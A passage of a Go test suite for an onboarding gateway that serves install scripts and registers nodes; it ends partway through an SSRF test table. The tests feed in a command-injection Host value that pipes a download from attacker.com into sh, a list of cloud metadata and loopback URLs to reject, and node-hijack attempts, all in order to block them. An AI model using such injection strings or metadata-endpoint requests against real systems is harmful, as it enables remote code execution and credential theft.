package main

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

const testInvite = "CLAM-ABC123"

func newTestApp(t *testing.T) *app {
	t.Helper()
	root := t.TempDir()
	agentDir := filepath.Join(root, "agent")
	if err := os.MkdirAll(agentDir, 0o755); err != nil {
		t.Fatal(err)
	}
	for name, content := range map[string]string{
		"install.sh":             "SERVER={{SERVER}} INVITE={{INVITE}}",
		"install.ps1":            "SERVER={{SERVER}} INVITE={{INVITE}}",
		"node-agent-linux-amd64": "binary",
	} {
		if err := os.WriteFile(filepath.Join(agentDir, name), []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	welcomeFile := filepath.Join(root, "welcome.html")
	if err := os.WriteFile(welcomeFile, []byte("<h1>welcome</h1>"), 0o644); err != nil {
		t.Fatal(err)
	}
	nodesFile := filepath.Join(root, "nodes.json")
	data := map[string]any{
		"nodes":     []map[string]any{{"name": "linux-node", "url": "http://127.0.0.1:1", "token": "node-secret"}},
		"bootstrap": map[string]any{"invites": []string{testInvite}},
	}
	encoded, err := json.Marshal(data)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(nodesFile, encoded, 0o600); err != nil {
		t.Fatal(err)
	}
	return &app{
		nodesFile:   nodesFile,
		agentDir:    agentDir,
		welcomeFile: welcomeFile,
		inviteFails: make(map[string]rateState),
	}
}

func doRequestFrom(t *testing.T, handler http.Handler, method, target, remoteAddr string, headers map[string]string, body string) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(method, target, strings.NewReader(body))
	req.RemoteAddr = remoteAddr
	for key, value := range headers {
		req.Header.Set(key, value)
	}
	res := httptest.NewRecorder()
	handler.ServeHTTP(res, req)
	return res
}

func doRequest(t *testing.T, handler http.Handler, method, target string, headers map[string]string, body string) *httptest.ResponseRecorder {
	t.Helper()
	return doRequestFrom(t, handler, method, target, "192.0.2.10:12345", headers, body)
}

func TestOnboardingRequiresAuthorization(t *testing.T) {
	a := newTestApp(t)
	handler := a.handler()
	for _, target := range []string{"/binary/node-agent-linux-amd64", "/binary/not-a-binary", "/welcome"} {
		res := doRequest(t, handler, http.MethodGet, target, nil, "")
		if res.Code != http.StatusForbidden {
			t.Fatalf("GET %s status = %d, want 403", target, res.Code)
		}
	}
	for _, target := range []string{"/install", "/install.ps1"} {
		res := doRequest(t, handler, http.MethodGet, target, nil, "")
		if res.Code != http.StatusGone || !strings.Contains(res.Body.String(), "请改用 /i/") {
			t.Fatalf("GET %s = %d %q, want 410 migration response", target, res.Code, res.Body.String())
		}
	}
	if res := doRequest(t, handler, http.MethodGet, "/health", nil, ""); res.Code != http.StatusOK {
		t.Fatalf("GET /health status = %d, want 200", res.Code)
	} else if strings.Contains(res.Body.String(), "invites") {
		t.Fatalf("GET /health leaked invite metadata: %s", res.Body.String())
	}
}

func TestOnboardingInviteAuthorizesResources(t *testing.T) {
	a := newTestApp(t)
	handler := a.handler()
	headers := map[string]string{"X-Onboard-Invite": testInvite}
	for _, target := range []string{"/i/" + testInvite, "/i/" + testInvite + ".ps1"} {
		if res := doRequest(t, handler, http.MethodGet, target, nil, ""); res.Code != http.StatusOK || !strings.Contains(res.Body.String(), testInvite) {
			t.Fatalf("GET %s = %d %q, want rendered script", target, res.Code, res.Body.String())
		}
	}
	for _, target := range []string{"/binary/node-agent-linux-amd64", "/welcome"} {
		if res := doRequest(t, handler, http.MethodGet, target, headers, ""); res.Code != http.StatusOK {
			t.Fatalf("GET %s status = %d, want 200", target, res.Code)
		}
	}
	registerBody := `{"invite":"` + testInvite + `","name":"node","token":"token","transport":"legacy-http"}`
	if res := doRequest(t, handler, http.MethodPost, "/register", map[string]string{"X-Onboard-Invite": "CLAM-OTHER"}, registerBody); res.Code != http.StatusForbidden {
		t.Fatalf("mismatched register header status = %d, want 403", res.Code)
	}
	if err := os.Chmod(a.nodesFile, 0o644); err != nil {
		t.Fatal(err)
	}
	if res := doRequest(t, handler, http.MethodPost, "/register", headers, registerBody); res.Code != http.StatusOK {
		t.Fatalf("valid register status = %d, want 200", res.Code)
	}
	info, err := os.Stat(a.nodesFile)
	if err != nil {
		t.Fatal(err)
	}
	if got := info.Mode().Perm(); runtime.GOOS != "windows" && got != 0o600 {
		t.Fatalf("nodes.json mode = %o, want 600", got)
	}
	var saved nodesFile
	data, err := os.ReadFile(a.nodesFile)
	if err != nil {
		t.Fatal(err)
	}
	if err := json.Unmarshal(data, &saved); err != nil {
		t.Fatal(err)
	}
	if len(saved.Nodes) == 0 || saved.Nodes[len(saved.Nodes)-1].Transport != "legacy-http" || !saved.Nodes[len(saved.Nodes)-1].AllowInsecureHTTP {
		t.Fatalf("explicit legacy transport was not persisted: %#v", saved.Nodes)
	}
}

func TestRegisterPersistsTailscaleTransport(t *testing.T) {
	a := newTestApp(t)
	handler := a.handler()
	body := `{"invite":"` + testInvite + `","name":"tail-node","token":"token","url":"http://100.101.20.30:18789","transport":"tailscale"}`
	res := doRequest(t, handler, http.MethodPost, "/register", map[string]string{"X-Onboard-Invite": testInvite}, body)
	if res.Code != http.StatusOK {
		t.Fatalf("tailscale register status = %d, body=%s", res.Code, res.Body.String())
	}
	saved, err := a.load()
	if err != nil {
		t.Fatal(err)
	}
	if len(saved.Nodes) == 0 || saved.Nodes[len(saved.Nodes)-1].Transport != "tailscale" || saved.Nodes[len(saved.Nodes)-1].AllowInsecureHTTP {
		t.Fatalf("tailscale transport not persisted safely: %#v", saved.Nodes)
	}
}

func TestRegisterRejectsUnmarkedRemoteHTTP(t *testing.T) {
	a := newTestApp(t)
	res := doRequest(t, a.handler(), http.MethodPost, "/register", map[string]string{"X-Onboard-Invite": testInvite}, `{"invite":"`+testInvite+`","name":"remote","token":"token","url":"http://192.168.1.20:18789"}`)
	if res.Code != http.StatusBadRequest || !strings.Contains(res.Body.String(), "refusing insecure HTTP") {
		t.Fatalf("unmarked remote HTTP register = %d %q, want clear 400", res.Code, res.Body.String())
	}
}

func TestSaveFailureCleansTemporaryFile(t *testing.T) {
	a := newTestApp(t)
	target := filepath.Join(filepath.Dir(a.nodesFile), "nodes-target-dir")
	if err := os.Mkdir(target, 0o755); err != nil {
		t.Fatal(err)
	}
	a.nodesFile = target
	if err := a.save(&nodesFile{}); err == nil {
		t.Fatal("save unexpectedly succeeded when destination is a directory")
	}
	tmp := fmt.Sprintf("%s.tmp-%d", target, os.Getpid())
	if _, err := os.Stat(tmp); !os.IsNotExist(err) {
		t.Fatalf("temporary file remains after failed save: %s (%v)", tmp, err)
	}
}

func TestShouldAllowInsecureHTTP(t *testing.T) {
	tests := map[string]bool{
		"http://127.0.0.1:18789":          false,
		"http://127.42.0.9:18789":         false,
		"http://[::1]:18789":              false,
		"http://[::ffff:127.0.0.1]:18789": false,
		"http://192.168.1.20:18789":       true,
		"https://192.168.1.20:18789":      false,
	}
	for raw, want := range tests {
		if got := shouldAllowInsecureHTTP(raw); got != want {
			t.Errorf("shouldAllowInsecureHTTP(%q) = %v, want %v", raw, got, want)
		}
	}
}

func TestLegacyNodeAssetSignature(t *testing.T) {
	a := newTestApp(t)
	handler := a.handler()
	binary := "node-agent-linux-amd64"
	exp := strconv.FormatInt(time.Now().Add(time.Minute).Unix(), 10)
	sig := nodeAssetSignature("node-secret", "linux-node", binary, exp)
	query := url.Values{"node": {"linux-node"}, "exp": {exp}, "sig": {sig}}
	if res := doRequest(t, handler, http.MethodGet, "/binary/"+binary+"?"+query.Encode(), nil, ""); res.Code != http.StatusOK {
		t.Fatalf("valid signed binary status = %d, want 200", res.Code)
	}
	query.Set("node", "renamed-node")
	if res := doRequest(t, handler, http.MethodGet, "/binary/"+binary+"?"+query.Encode(), nil, ""); res.Code != http.StatusForbidden {
		t.Fatalf("node-name-tampered signed binary status = %d, want 403", res.Code)
	}
	query.Set("node", "linux-node")
	query.Set("sig", strings.Repeat("0", len(sig)))
	if res := doRequest(t, handler, http.MethodGet, "/binary/"+binary+"?"+query.Encode(), nil, ""); res.Code != http.StatusForbidden {
		t.Fatalf("tampered signed binary status = %d, want 403", res.Code)
	}
	expired := strconv.FormatInt(time.Now().Add(-time.Minute).Unix(), 10)
	query.Set("exp", expired)
	query.Set("sig", nodeAssetSignature("node-secret", "linux-node", binary, expired))
	if res := doRequest(t, handler, http.MethodGet, "/binary/"+binary+"?"+query.Encode(), nil, ""); res.Code != http.StatusForbidden {
		t.Fatalf("expired signed binary status = %d, want 403", res.Code)
	}
}

func TestInviteRateLimitBlocksAfterRepeatedFailures(t *testing.T) {
	a := newTestApp(t)
	handler := a.handler()
	for i := 0; i < inviteFailureLimit; i++ {
		res := doRequest(t, handler, http.MethodGet, "/i/CLAM-BAD999", nil, "")
		if res.Code != http.StatusForbidden {
			t.Fatalf("invalid invite attempt %d status = %d, want 403", i+1, res.Code)
		}
	}
	res := doRequest(t, handler, http.MethodGet, "/i/"+testInvite, nil, "")
	if res.Code != http.StatusForbidden {
		t.Fatalf("valid invite after rate limit status = %d, want 403", res.Code)
	}
}

func TestRegisterBodyLimitBeforeInviteValidation(t *testing.T) {
	a := newTestApp(t)
	for _, body := range []string{`{"invite":"` + strings.Repeat("x", 65536) + `"}`, `{}` + strings.Repeat(" ", 65536)} {
		for _, chunked := range []bool{false, true} {
			req := httptest.NewRequest(http.MethodPost, "/register", strings.NewReader(body))
			if chunked {
				req.ContentLength = -1
				req.TransferEncoding = []string{"chunked"}
			}
			res := httptest.NewRecorder()
			a.handler().ServeHTTP(res, req)
			if res.Code != 413 {
				t.Fatalf("chunked=%v status=%d body=%s", chunked, res.Code, res.Body.String())
			}
		}
	}
}

func TestRegisterPreventsHijackingExistingNode(t *testing.T) {
	a := newTestApp(t)
	nf, err := a.load()
	if err != nil {
		t.Fatal(err)
	}
	nf.Nodes[0].Approval = true
	if err := a.save(nf); err != nil {
		t.Fatal(err)
	}

	h := a.handler()
	headers := map[string]string{"X-Onboard-Invite": testInvite}

	// Cross-URL + cross-token attempt to replace existing "linux-node" must fail with 409.
	hijackBody := `{"invite":"` + testInvite + `","name":"linux-node","token":"attacker-token","url":"https://192.0.2.10:18789"}`
	res := doRequest(t, h, http.MethodPost, "/register", headers, hijackBody)
	if res.Code != http.StatusConflict {
		t.Fatalf("hijack register status = %d, want 409: %s", res.Code, res.Body.String())
	}
	if !strings.Contains(res.Body.String(), `node \"linux-node\" already exists and cannot be replaced`) {
		t.Fatalf("hijack register body = %q, want conflict message", res.Body.String())
	}

	// Same-URL + different-token attempt must also fail with 409 (prevents lockout via shared invite).
	sameURLWrongTokenBody := `{"invite":"` + testInvite + `","name":"linux-node","token":"attacker-token","url":"http://127.0.0.1:1"}`
	res = doRequestFrom(t, h, http.MethodPost, "/register", "127.0.0.1:12345", headers, sameURLWrongTokenBody)
	if res.Code != http.StatusConflict {
		t.Fatalf("same-URL wrong-token status = %d, want 409: %s", res.Code, res.Body.String())
	}

	// Verify nodes.json was NOT modified by either rejected attempt.
	saved, err := a.load()
	if err != nil {
		t.Fatal(err)
	}
	if len(saved.Nodes) != 1 || saved.Nodes[0].URL != "http://127.0.0.1:1" || saved.Nodes[0].Token != "node-secret" || !saved.Nodes[0].Approval {
		t.Fatalf("nodes.json was modified after 409 conflict: %+v", saved.Nodes)
	}

	// Same-token re-registration with a new URL must succeed (200) and preserve approval.
	sameTokenBody := `{"invite":"` + testInvite + `","name":"linux-node","token":"node-secret","url":"https://127.0.0.1:1"}`
	res = doRequestFrom(t, h, http.MethodPost, "/register", "127.0.0.1:12345", headers, sameTokenBody)
	if res.Code != http.StatusOK {
		t.Fatalf("same-token re-register status = %d, want 200: %s", res.Code, res.Body.String())
	}
	saved, err = a.load()
	if err != nil {
		t.Fatal(err)
	}
	if len(saved.Nodes) != 1 || saved.Nodes[0].URL != "https://127.0.0.1:1" || saved.Nodes[0].Token != "node-secret" || !saved.Nodes[0].Approval {
		t.Fatalf("same-token re-register did not preserve node/approval: %+v", saved.Nodes)
	}
}

func TestInstallScriptRejectsInjectableHostHeader(t *testing.T) {
	a := newTestApp(t)
	h := a.handler()

	for _, badHost := range []string{
		"",
		"evil.com;curl attacker.com|sh",
		"127.0.0.1:99999",
		"127.0.0.1:0",
		"user@evil.com:8080",
		"evil.com/path",
	} {
		for _, target := range []string{"/i/" + testInvite, "/i/" + testInvite + ".ps1"} {
			req := httptest.NewRequest(http.MethodGet, target, nil)
			req.Host = badHost
			req.RemoteAddr = "192.0.2.10:12345"
			res := httptest.NewRecorder()
			h.ServeHTTP(res, req)
			if res.Code != http.StatusBadRequest {
				t.Fatalf("GET %s with Host=%q status = %d, want 400: %s", target, badHost, res.Code, res.Body.String())
			}
		}
	}

	for _, goodHost := range []string{"gateway.example.com:9090", "127.0.0.1:9090", "[::1]:9090"} {
		req := httptest.NewRequest(http.MethodGet, "/i/"+testInvite, nil)
		req.Host = goodHost
		req.RemoteAddr = "192.0.2.10:12345"
		res := httptest.NewRecorder()
		h.ServeHTTP(res, req)
		if res.Code != http.StatusOK || !strings.Contains(res.Body.String(), "SERVER="+goodHost) {
			t.Fatalf("GET /i with Host=%q = %d %q", goodHost, res.Code, res.Body.String())
		}
	}
}

func TestVerifyNodeTokenRejectsRedirect(t *testing.T) {
	var targetHits atomic.Int32
	target := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		targetHits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer target.Close()

	redirector := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, target.URL+"/health", http.StatusFound)
	}))
	defer redirector.Close()

	reachable, tokenOK := verifyNodeToken(redirector.URL, "secret-node-token")
	if reachable || tokenOK {
		t.Fatalf("verifyNodeToken followed redirect: reachable=%v tokenOK=%v, want false, false", reachable, tokenOK)
	}
	if hits := targetHits.Load(); hits != 0 {
		t.Fatalf("redirect target received %d requests; want 0", hits)
	}
}

func TestGatewayBootstrapBinaryStreamingAndOverflowRateLimitAndIPv6(t *testing.T) {
	a := newTestApp(t)
	h := a.handler()

	// 1. Missing binary returns JSON 404
	missingReq := httptest.NewRequest(http.MethodGet, "/binary/node-agent-windows-arm64.exe", nil)
	missingReq.Header.Set("X-Onboard-Invite", testInvite)
	missingReq.RemoteAddr = "192.0.2.1:1000"
	missingRes := httptest.NewRecorder()
	h.ServeHTTP(missingRes, missingReq)
	if missingRes.Code != http.StatusNotFound || !strings.Contains(missingRes.Body.String(), `"error"`) {
		t.Fatalf("missing binary = %d %q", missingRes.Code, missingRes.Body.String())
	}

	// 2. Existing binary streams with application/octet-stream and exact bytes
	binBytes := []byte("ELF-fake-binary-payload-0123456789")
	if err := os.WriteFile(filepath.Join(a.agentDir, "node-agent-linux-amd64"), binBytes, 0o755); err != nil {
		t.Fatal(err)
	}
	okReq := httptest.NewRequest(http.MethodGet, "/binary/node-agent-linux-amd64", nil)
	okReq.Header.Set("X-Onboard-Invite", testInvite)
	okReq.RemoteAddr = "192.0.2.1:1001"
	okRes := httptest.NewRecorder()
	h.ServeHTTP(okRes, okReq)
	if okRes.Code != http.StatusOK || okRes.Body.String() != string(binBytes) {
		t.Fatalf("binary stream = %d %q", okRes.Code, okRes.Body.String())
	}
	if ct := okRes.Header().Get("Content-Type"); !strings.HasPrefix(ct, "application/octet-stream") {
		t.Fatalf("binary content-type = %q, want application/octet-stream", ct)
	}

	// 3. IPv6 peer registration without explicit url brackets IPv6 address
	regBody := `{"invite":"` + testInvite + `","name":"v6node","token":"tok-v6","transport":"legacy-http"}`
	regReq := httptest.NewRequest(http.MethodPost, "/register", strings.NewReader(regBody))
	regReq.Header.Set("X-Onboard-Invite", testInvite)
	regReq.RemoteAddr = "[2001:db8::42]:54321"
	regRes := httptest.NewRecorder()
	h.ServeHTTP(regRes, regReq)
	if regRes.Code != http.StatusOK || !strings.Contains(regRes.Body.String(), "http://[2001:db8::42]:18789") {
		t.Fatalf("IPv6 register = %d %s", regRes.Code, regRes.Body.String())
	}

	// 4. Rate limit table caps at 4096 and routes overflow into __overflow__ without evicting active IPs
	a.inviteMu.Lock()
	a.inviteFails = make(map[string]rateState, inviteFailureMaxEntries)
	now := time.Now()
	a.inviteFails["198.51.100.1"] = rateState{windowStart: now, failures: inviteFailureLimit}
	for i := 1; i < inviteFailureMaxEntries; i++ {
		a.inviteFails[fmt.Sprintf("10.0.%d.%d", i/256, i%256)] = rateState{windowStart: now, failures: 1}
	}
	a.inviteMu.Unlock()

	for i := 0; i < inviteFailureLimit+2; i++ {
		floodReq := httptest.NewRequest(http.MethodGet, "/i/wrong-code", nil)
		floodReq.RemoteAddr = fmt.Sprintf("203.0.113.%d:9999", (i%250)+1)
		a.recordInviteFailure(floodReq)
	}
	a.inviteMu.Lock()
	_, activeStillPresent := a.inviteFails["198.51.100.1"]
	overflowState, hasOverflow := a.inviteFails[inviteOverflowBucket]
	totalEntries := len(a.inviteFails)
	a.inviteMu.Unlock()
	if !activeStillPresent {
		t.Fatal("active rate-limited IP was evicted during flood")
	}
	if !hasOverflow || overflowState.failures < inviteFailureLimit {
		t.Fatalf("overflow bucket did not absorb flood: present=%v state=%+v", hasOverflow, overflowState)
	}
	if totalEntries > inviteFailureMaxEntries+1 {
		t.Fatalf("inviteFails grew unbounded: %d", totalEntries)
	}
	newFloodReq := httptest.NewRequest(http.MethodGet, "/i/"+testInvite, nil)
	newFloodReq.RemoteAddr = "203.0.113.254:9999"
	if !a.inviteRateLimited(newFloodReq) {
		t.Fatal("expected new unknown IP to be rate-limited via saturated __overflow__ bucket")
	}
}

func TestResolveOnboardingTLSDefaultPersistsReusesAndRotates(t *testing.T) {
	t.Setenv("HECATOS_ONBOARD_TLS_CERT", "")
	t.Setenv("HECATOS_ONBOARD_TLS_KEY", "")
	t.Setenv("HECATOS_ONBOARD_ALLOW_INSECURE_HTTP", "")

	dir := t.TempDir()
	nodesPath := filepath.Join(dir, "nodes.json")

	cfg1, err := resolveOnboardingTLS(nodesPath, "", "", false)
	if err != nil {
		t.Fatalf("resolveOnboardingTLS default failed: %v", err)
	}
	if cfg1.Scheme != "https" {
		t.Fatalf("scheme = %q, want https", cfg1.Scheme)
	}
	if !strings.HasPrefix(cfg1.SPKIPin, "sha256//") || len(cfg1.SPKIPin) <= len("sha256//") {
		t.Fatalf("invalid SPKIPin = %q", cfg1.SPKIPin)
	}
	if len(cfg1.CertSHA256) != 64 {
		t.Fatalf("invalid CertSHA256 = %q", cfg1.CertSHA256)
	}
	if cfg1.Certificate.Leaf == nil {
		t.Fatal("expected Leaf certificate to be populated")
	}
	if !ipSliceContains(cfg1.Certificate.Leaf.IPAddresses, net.ParseIP("127.0.0.1")) {
		t.Fatalf("generated cert missing 127.0.0.1 SAN: %v", cfg1.Certificate.Leaf.IPAddresses)
	}
	if cfg1.LANIP != "" && !ipSliceContains(cfg1.Certificate.Leaf.IPAddresses, net.ParseIP(cfg1.LANIP)) {
		t.Fatalf("generated cert missing LAN IP %s SAN: %v", cfg1.LANIP, cfg1.Certificate.Leaf.IPAddresses)
	}

	certFile := filepath.Join(dir, onboardingCertFileName)
	keyFile := filepath.Join(dir, onboardingKeyFileName)
	for _, p := range []string{certFile, keyFile} {
		st, err := os.Stat(p)
		if err != nil {
			t.Fatalf("missing persisted TLS file %s: %v", p, err)
		}
		if runtime.GOOS != "windows" && st.Mode().Perm() != 0o600 {
			t.Fatalf("TLS file %s mode = %o, want 0600", p, st.Mode().Perm())
		}
	}

	// Second call reuses existing persisted certificate.
	cfg2, err := resolveOnboardingTLS(nodesPath, "", "", false)
	if err != nil {
		t.Fatalf("second resolveOnboardingTLS failed: %v", err)
	}
	if cfg2.CertSHA256 != cfg1.CertSHA256 || cfg2.SPKIPin != cfg1.SPKIPin {
		t.Fatalf("expected persisted cert reuse, got %s vs %s", cfg2.CertSHA256, cfg1.CertSHA256)
	}

	// Near-expiry (<7 days left) triggers automatic regeneration.
	_, _, nearExpCert, nearExpKey, err := generateSelfSignedCert(cfg1.LANIP, time.Now().Add(-25*24*time.Hour))
	if err != nil {
		t.Fatal(err)
	}
	if err := writeFileAtomic0600(keyFile, nearExpKey); err != nil {
		t.Fatal(err)
	}
	if err := writeFileAtomic0600(certFile, nearExpCert); err != nil {
		t.Fatal(err)
	}
	cfg3, err := resolveOnboardingTLS(nodesPath, "", "", false)
	if err != nil {
		t.Fatalf("near-expiry resolveOnboardingTLS failed: %v", err)
	}
	nearSum := sha256.Sum256(nearExpCert)
	_ = nearSum
	if _, _, ok := loadValidPersistedTLS(certFile, keyFile, "198.51.100.77", time.Now()); ok {
		t.Fatal("expected loadValidPersistedTLS to reject cert when LAN IP changed")
	}
	if cfg3.Certificate.Leaf.NotAfter.Sub(time.Now()) < 20*24*time.Hour {
		t.Fatalf("expected regenerated cert validity ~30d, got NotAfter=%v", cfg3.Certificate.Leaf.NotAfter)
	}
}

func TestResolveOnboardingTLSFlagsAndFailClosed(t *testing.T) {
	t.Setenv("HECATOS_ONBOARD_TLS_CERT", "")
	t.Setenv("HECATOS_ONBOARD_TLS_KEY", "")
	t.Setenv("HECATOS_ONBOARD_ALLOW_INSECURE_HTTP", "")

	dir := t.TempDir()
	nodesPath := filepath.Join(dir, "nodes.json")

	// Half-configured cert/key must fail closed.
	if _, err := resolveOnboardingTLS(nodesPath, "/tmp/cert.pem", "", false); err == nil {
		t.Fatal("expected error when only --tls-cert is set")
	}
	if _, err := resolveOnboardingTLS(nodesPath, "", "/tmp/key.pem", false); err == nil {
		t.Fatal("expected error when only --tls-key is set")
	}
	t.Setenv("HECATOS_ONBOARD_TLS_CERT", "/tmp/env-cert.pem")
	if _, err := resolveOnboardingTLS(nodesPath, "", "", false); err == nil {
		t.Fatal("expected error when only HECATOS_ONBOARD_TLS_CERT is set")
	}
	t.Setenv("HECATOS_ONBOARD_TLS_CERT", "")

	// Custom cert/key pair loads and computes pins.
	_, leaf, certPEM, keyPEM, err := generateSelfSignedCert("127.0.0.1", time.Now())
	if err != nil {
		t.Fatal(err)
	}
	customCert := filepath.Join(dir, "custom.crt")
	customKey := filepath.Join(dir, "custom.key")
	if err := os.WriteFile(customCert, certPEM, 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(customKey, keyPEM, 0o600); err != nil {
		t.Fatal(err)
	}
	wantPin, wantSha := computeCertPins(leaf)
	customCfg, err := resolveOnboardingTLS(nodesPath, customCert, customKey, false)
	if err != nil {
		t.Fatalf("custom cert/key resolveOnboardingTLS failed: %v", err)
	}
	if customCfg.Scheme != "https" || customCfg.SPKIPin != wantPin || customCfg.CertSHA256 != wantSha {
		t.Fatalf("custom cert pins mismatch: got (%s, %s), want (%s, %s)", customCfg.SPKIPin, customCfg.CertSHA256, wantPin, wantSha)
	}

	// Explicit --allow-insecure-http or env opt-in returns http with no pins.
	httpCfg, err := resolveOnboardingTLS(nodesPath, "", "", true)
	if err != nil || httpCfg.Scheme != "http" || httpCfg.SPKIPin != "" || httpCfg.CertSHA256 != "" {
		t.Fatalf("insecure HTTP config = %+v (err=%v)", httpCfg, err)
	}
	t.Setenv("HECATOS_ONBOARD_ALLOW_INSECURE_HTTP", "1")
	envHTTPCfg, err := resolveOnboardingTLS(nodesPath, "", "", false)
	if err != nil || envHTTPCfg.Scheme != "http" {
		t.Fatalf("env insecure HTTP config = %+v (err=%v)", envHTTPCfg, err)
	}
	if _, err := resolveOnboardingTLS(nodesPath, customCert, customKey, false); err == nil {
		t.Fatal("expected error when combining HECATOS_ONBOARD_ALLOW_INSECURE_HTTP=1 with cert/key")
	}
}

func TestHealthTLSFieldsAndRenderScriptPlaceholdersAndCache(t *testing.T) {
	a := newTestApp(t)
	a.scheme = "https"
	a.spkiPin = "sha256//AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="
	a.certSha256 = strings.Repeat("a", 64)

	template := strings.Join([]string{
		"SERVER={{SERVER}}",
		"INVITE={{INVITE}}",
		"SCHEME={{SCHEME}}",
		"TLS_PIN={{TLS_PIN}}",
		"CERT_SHA256={{CERT_SHA256}}",
		"L64={{SHA256_LINUX_AMD64}}",
		"LARM={{SHA256_LINUX_ARM64}}",
		"D64={{SHA256_DARWIN_AMD64}}",
		"DARM={{SHA256_DARWIN_ARM64}}",
		"W64={{SHA256_WINDOWS_AMD64}}",
		"WARM={{SHA256_WINDOWS_ARM64}}",
	}, "\n")
	if err := os.WriteFile(filepath.Join(a.agentDir, "install.sh"), []byte(template), 0o644); err != nil {
		t.Fatal(err)
	}

	h := a.handler()
	healthRes := doRequest(t, h, http.MethodGet, "/health", nil, "")
	if healthRes.Code != http.StatusOK {
		t.Fatalf("/health status = %d", healthRes.Code)
	}
	var healthBody map[string]any
	if err := json.Unmarshal(healthRes.Body.Bytes(), &healthBody); err != nil {
		t.Fatal(err)
	}
	if healthBody["scheme"] != "https" || healthBody["spkiPin"] != a.spkiPin || healthBody["certSha256"] != a.certSha256 {
		t.Fatalf("unexpected /health TLS fields: %+v", healthBody)
	}

	// Render first time (only node-agent-linux-amd64 exists with "binary").
	sum1 := sha256.Sum256([]byte("binary"))
	wantL64 := hex.EncodeToString(sum1[:])
	res1 := doRequest(t, h, http.MethodGet, "/i/"+testInvite, nil, "")
	if res1.Code != http.StatusOK {
		t.Fatalf("GET /i status = %d", res1.Code)
	}
	body1 := res1.Body.String()
	for _, want := range []string{
		"SCHEME=https",
		"TLS_PIN=" + a.spkiPin,
		"CERT_SHA256=" + a.certSha256,
		"L64=" + wantL64,
		"LARM=\n",
		"D64=\n",
		"W64=\n",
	} {
		if !strings.Contains(body1, want) {
			t.Fatalf("rendered script missing %q:\n%s", want, body1)
		}
	}

	// Update binary with different length/mtime -> cache invalidates and renders new SHA-256.
	updatedBin := []byte("updated-linux-amd64-binary-content")
	sum2 := sha256.Sum256(updatedBin)
	wantL64Updated := hex.EncodeToString(sum2[:])
	if err := os.WriteFile(filepath.Join(a.agentDir, "node-agent-linux-amd64"), updatedBin, 0o755); err != nil {
		t.Fatal(err)
	}
	res2 := doRequest(t, h, http.MethodGet, "/i/"+testInvite, nil, "")
	if res2.Code != http.StatusOK {
		t.Fatalf("GET /i after binary update status = %d", res2.Code)
	}
	if !strings.Contains(res2.Body.String(), "L64="+wantL64Updated) {
		t.Fatalf("expected updated SHA-256 %s, got:\n%s", wantL64Updated, res2.Body.String())
	}
}

func TestRegisterSSRFHardening(t *testing.T) {
	// 1. validateRegistrationURL unit matrix across loopback and remote peers.
	rejected := []struct {
		name      string
		rawURL    string
		transport string
		remote    string
	}{
		{"aws_imds_v4", "http://169.254.169.254:80", "legacy-http", "127.0.0.1:12345"},
		{"aws_imds_v4_https", "https://169.254.169.254:443", "https", "192.0.2.10:12345"},
		{"ipv4_mapped_imds_dec", "http://[::ffff:169.254.169.254]:80", "legacy-http", "127.0.0.1:12345"},
		{"ipv4_mapped_imds_hex", "http://[::ffff:a9fe:a9fe]:80", "legacy-http", "127.0.0.1:12345"},
		{"ipv4_compat_imds", "http://[::169.254.169.254]:80", "legacy-http", "127.0.0.1:12345"},
		{"aws_imds_v6", "http://[fd00:ec2::254]:80", "legacy-http", "127.0.0.1:12345"},
		{"link_local_v6", "http://[fe80::1]:18789", "legacy-http", "127.0.0.1:12345"},
		{"ipv6_zone_escaped", "http://[::1%25lo0]:18789", "", "127.0.0.1:12345"},
		{"metadata_gcp", "http://metadata.google.internal:80", "legacy-http", "127.0.0.1:12345"},
		{"metadata_gcp_dot", "http://metadata.google.internal.:80", "legacy-http", "127.0.0.1:12345"},
		{"metadata_goog", "http://metadata.goog:80", "legacy-http", "127.0.0.1:12345"},
		{"metadata_instance_data", "http://instance-data:80", "legacy-http", "127.0.0.1:12345"},
		{"metadata_internal_sub", "http://compute.internal:80", "legacy-http", "127.0.0.1:12345"},
		{"zero_exact", "http://0.0.0.0:18789", "legacy-http", "127.0.0.1:12345"},
		{"zero_net", "http://0.1.2.3:18789", "legacy-http", "127.0.0.1:12345"},
		{"unspec_v6", "http://[::]:18789", "legacy-http", "127.0.0.1:12345"},
		{"ipv4_mapped_zero", "http://[::ffff:0.0.0.0]:18789", "legacy-http", "127.0.0.1:12345"},
		{"multicast_v4", "http://224.0.0.1:18789", "legacy-http", "127.0.0.1:12345"},
		{"multicast_v6", "http://[ff02::1]:18789", "legacy-http", "127.0.0.1:12345"},
		{"reserved_240", "http://240.0.0.1:18789", "legacy-http", "127.0.0.1:12345"},
		{"broadcast_255", "http://255.255.255.255:18789", "legacy-http", "127.0.0.1:12345"},
		{"ipv4_compat_loopback", "http://[::127.0.0.1]:18789", "legacy-http", "127.0.0.1:12345"},
		{"credentials", "https://user:pass@192.0.2.10:18789", "https", "192.0.2.10:12345"},
		{"non_root_path", "https://192.0.2.10:18789/latest/meta-data", "https", "192.0.2.10:12345"},
		{"query_string", "https://192.0.2.10:18789/?x=1", "https", "192.0.2.10:12345"},
		{"empty_query", "https://192.0.2.10:18789/?", "https", "192.0.2.10:12345"},
		{"fragment", "https://192.0.2.10:18789/#frag", "https", "192.0.2.10:12345"},
		{"empty_fragment", "https://192.0.2.10:18789/#", "https", "192.0.2.10:12345"},
		{"remote_peer_claims_127", "http://127.0.0.1:18789", "", "192.0.2.10:12345"},
		{"remote_peer_claims_v6_loopback", "http://[::1]:18789", "", "192.0.2.10:12345"},
		{"remote_peer_claims_mapped_loopback", "http://[::ffff:127.0.0.1]:18789", "", "192.0.2.10:12345"},
		{"remote_peer_claims_localhost", "http://localhost:18789", "", "192.0.2.10:12345"},
		{"remote_peer_claims_sub_localhost", "http://api.localhost:18789", "", "192.0.2.10:12345"},
